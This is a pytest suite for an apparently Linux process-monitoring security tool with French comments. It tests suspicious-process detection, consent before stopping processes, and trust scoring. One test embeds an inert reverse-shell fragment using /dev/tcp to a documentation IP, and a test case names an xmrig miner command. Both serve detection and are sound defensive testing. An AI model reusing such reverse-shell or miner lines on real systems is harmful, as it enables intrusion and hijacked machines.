import os
import subprocess
import sys
from dataclasses import replace

import pytest

from michel.actions import ActionError, Gate, actions_for
from michel.analysis import score
from michel.origin import Origin
from michel.platforms import system
from michel.processes import Sentry, check_process, scan

proc = pytest.importorskip("michel.platforms.linux.proc")
_origin = proc._origin


@pytest.fixture
def child():
    process = subprocess.Popen(
        [sys.executable, "-c", "print('ok', flush=True); input()"],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
    )
    assert process.stdout
    process.stdout.readline()  # démarré
    yield process
    process.kill()
    process.communicate()


@pytest.fixture
def gate(tmp_path):
    return Gate(tmp_path, lambda text: None)


def find(pid):
    return next(p for p in scan() if p.pid == pid)


@pytest.mark.parametrize(
    ("command", "program", "reason"),
    [
        ("x", "/memfd:x (deleted)", "mémoire"),
        ("/tmp/x", "/tmp/x", "temporaire"),
        ("[kworker/0:1]", "/home/u/x", "noyau"),
        ("xmrig -o pool", "/usr/bin/xmrig", "mineur"),
        ("vim", "/usr/bin/vim (deleted)", "supprimé"),
    ],
)
def test_suspicious(command, program, reason):
    assert any(reason in text for _, text in check_process(command, program))


def test_same_sign_counts_once():
    found = check_process("/tmp/x", "/tmp/x")
    assert score("processus", "/tmp/x", found, 90).trust == 55


def test_ordinary():
    assert check_process("/usr/bin/vim notes.txt", "/usr/bin/vim") == []


def test_scan_reads_a_real_process(child):
    process = find(child.pid)
    assert process.event.kind == "processus"
    assert process.program and process.memory > 0
    assert str(os.getpid()) in process.parent


def test_michel_does_not_offer_to_stop_itself():
    assert actions_for(find(os.getpid()).event) == []


def test_stop_needs_consent(child, gate):
    [action] = actions_for(find(child.pid).event)
    assert action.risky
    with pytest.raises(ActionError):
        gate.execute(action)
    assert child.poll() is None
    gate.grant(action, remember=True)
    assert gate.execute(action)[0] == "Processus arrêté."
    child.wait(5)
    assert not gate.allowed(action)


def test_reused_number_is_not_stopped(child, gate):
    [action] = actions_for(find(child.pid).event)
    other = replace(action, event=replace(action.event, started="1"))
    gate.grant(other)
    with pytest.raises(ActionError):
        gate.execute(other)
    assert child.poll() is None


def test_session_processes_have_their_own_warning(child):
    [action] = actions_for(find(child.pid).event)
    shell = replace(action, event=replace(action.event, subject="/usr/bin/gnome-shell"))
    assert "session" in shell.warning and "session" not in action.warning


@pytest.fixture
def folder(tmp_path, monkeypatch):
    """Un faux /proc/<pid>, où seul « /usr/bin/outil » vient d'un paquet."""

    def find(paths):
        known = {"/usr/bin/outil": Origin("package", "outil")}
        return {path: known.get(path, Origin("unknown", path)) for path in paths}

    monkeypatch.setattr("michel.origin.find", find)
    (tmp_path / "cgroup").write_text("0::/user.slice/app.scope\n", encoding="utf-8")
    return tmp_path


def test_unreadable_program_is_only_half_trusted(folder):
    assert _origin(folder, ["/usr/bin/outil"], "").kind == "declared"
    assert _origin(folder, ["nginx: master"], "").unknown
    (folder / "cgroup").write_text(
        "0::/system.slice/docker-12ab.scope\n", encoding="utf-8"
    )
    assert _origin(folder, ["nginx: master"], "").unknown
    (folder / "cgroup").write_text("0::/system.slice/cups.service\n", encoding="utf-8")
    assert _origin(folder, ["cupsd"], "") == Origin("service", "cups")


def test_same_path_in_a_container_is_not_the_same_file(folder):
    (folder / "exe").write_text("autre fichier que /usr/bin/outil", encoding="utf-8")
    assert _origin(folder, ["outil"], "/usr/bin/outil").unknown
    (folder / "root").mkdir()
    (folder / "root/.flatpak-info").write_text(
        "[Application]\nname=org.outil\n", encoding="utf-8"
    )
    assert _origin(folder, ["outil"], "/usr/bin/outil") == Origin(
        "flatpak", "org.outil"
    )


def test_updated_program_keeps_part_of_its_trust(folder):
    assert _origin(folder, ["outil"], "/usr/bin/outil (deleted)").cap == 75
    assert _origin(folder, ["x"], "/home/u/x (deleted)").unknown


def test_script_counts_more_than_its_interpreter(tmp_path):
    path = tmp_path / "x.py"
    path.write_text("print('ok', flush=True); input()", encoding="utf-8")
    pipe = subprocess.PIPE
    command = [sys.executable, "x.py"]
    with subprocess.Popen(command, cwd=tmp_path, stdin=pipe, stdout=pipe) as process:
        assert process.stdout
        process.stdout.readline()
        event = find(process.pid).event
        process.kill()
    assert event.trust <= 60 and "inconnue" in event.origin


def test_sentry_reports_existing_then_new_only_once(tmp_path):
    def start(text):
        path = tmp_path / text
        # « /tmp/ » compte ici, où que soit le dossier de test.
        code = f"# {text} >& /dev/tcp/203.0.113.5/4444\nprint(flush=True); input()"
        path.write_text(code, encoding="utf-8")
        process = subprocess.Popen(
            [sys.executable, "-c", code], stdin=subprocess.PIPE, stdout=subprocess.PIPE
        )
        assert process.stdout
        process.stdout.readline()
        return process

    def mine(found):
        return {p.pid for p in found} & {p.pid for p in running}

    # Lancés par le test, donc enfants de Michel : à compter quand même ici.
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr("michel.processes.os.getpid", lambda: 0)
        running = [start("un")]
        # Sans ceux de la machine : une autre suite de tests peut lancer les mêmes.
        only = lambda _system: {process.pid for process in running}  # noqa: E731
        patch.setattr(type(system()), "pids", only)
        sentry = Sentry()
        assert mine(sentry.check()) == {running[0].pid}
        assert mine(sentry.check(everything=True)) == set()
        running.append(start("deux"))
        # Même programme et mêmes signes : déjà signalé.
        assert mine(sentry.check()) == set()
        assert mine(Sentry().check()) != set()
    # Avec le vrai numéro, un enfant de Michel n'alerte pas.
    assert mine(Sentry().check()) == set()
    for process in running:
        process.kill()
        process.communicate()
